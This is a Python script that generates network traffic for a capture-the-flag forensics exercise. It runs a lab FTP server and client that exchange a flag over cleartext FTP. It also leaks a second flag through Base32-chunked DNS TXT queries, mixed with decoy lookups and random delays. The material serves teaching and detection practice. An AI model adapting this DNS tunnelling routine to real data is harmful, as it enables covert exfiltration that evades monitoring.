"""Traffic generators for the Chapter 1 Mini-CTF pcap (used by make_ctf.sh).

  python ctf_actors.py ftpserver   -> FTP server 172.30.1.50 (needs pyftpdlib)
  python ctf_actors.py ftpclient   -> logs in as backup and downloads db_backup_note.txt
  python ctf_actors.py dnsexfil    -> leaks a flag through DNS queries (Base32 labels)
"""
import base64
import ftplib
import io
import os
import random
import socket
import struct
import sys
import time

FTP_USER, FTP_PASS = "backup", "Bkp#2026-ns"
FLAG_FTP = os.environ.get("FLAG_FTP", "FLAG{ftp_sends_everything_in_clear}")
FLAG_DNS = os.environ.get("FLAG_DNS", "FLAG{dns_tunnels_whisper_data_out}")
FTP_HOST = "172.30.1.50"
DNS_SERVER = "172.30.1.10"     # any reachable host: the queries themselves carry the data


def ftpserver():
    from pyftpdlib.authorizers import DummyAuthorizer
    from pyftpdlib.handlers import FTPHandler
    from pyftpdlib.servers import FTPServer
    root = "/srv/ftp"
    os.makedirs(root, exist_ok=True)
    with open(f"{root}/db_backup_note.txt", "w") as f:
        f.write("NorthStar Shop - nightly DB backup note\n"
                "backup host : 172.30.1.50\n"
                "mysql dump  : /backup/shop_2026-11-15.sql.gz (encrypted? NO)\n"
                f"verification: {FLAG_FTP}\n")
    with open(f"{root}/README.txt", "w") as f:
        f.write("Backup share. Authorized staff only.\n")
    auth = DummyAuthorizer()
    auth.add_user(FTP_USER, FTP_PASS, root, perm="elr")
    h = FTPHandler
    h.authorizer = auth
    h.banner = "NorthStar backup FTP ready."
    h.passive_ports = range(30000, 30011)
    FTPServer(("0.0.0.0", 21), h).serve_forever()


def ftpclient():
    time.sleep(8)
    ftp = ftplib.FTP(FTP_HOST, timeout=10)
    ftp.login(FTP_USER, FTP_PASS)
    ftp.retrlines("LIST")
    buf = io.BytesIO()
    ftp.retrbinary("RETR db_backup_note.txt", buf.write)
    ftp.quit()
    print("ftp done", len(buf.getvalue()))


def dns_query(name, qtype=1):
    tid = random.randint(0, 0xFFFF)
    hdr = struct.pack(">HHHHHH", tid, 0x0100, 1, 0, 0, 0)
    q = b"".join(bytes([len(p)]) + p.encode() for p in name.split(".")) + b"\x00"
    return hdr + q + struct.pack(">HH", qtype, 1)


def dnsexfil():
    time.sleep(14)
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    data = base64.b32encode(FLAG_DNS.encode()).decode().rstrip("=")
    chunks = [data[i:i + 12] for i in range(0, len(data), 12)]
    noise = ["www.northstar.test", "api.northstar.test", "update.vendor-av.test", "time.northstar.test"]
    for i, c in enumerate(chunks):
        s.sendto(dns_query(random.choice(noise)), (DNS_SERVER, 53))
        time.sleep(random.uniform(0.6, 1.4))
        s.sendto(dns_query(f"{i:02d}-{c.lower()}.x.northstar-cdn.test", 16), (DNS_SERVER, 53))  # TXT
        time.sleep(random.uniform(0.8, 2.0))
    print("dns done", len(chunks), "chunks")


if __name__ == "__main__":
    {"ftpserver": ftpserver, "ftpclient": ftpclient, "dnsexfil": dnsexfil}[sys.argv[1]]()
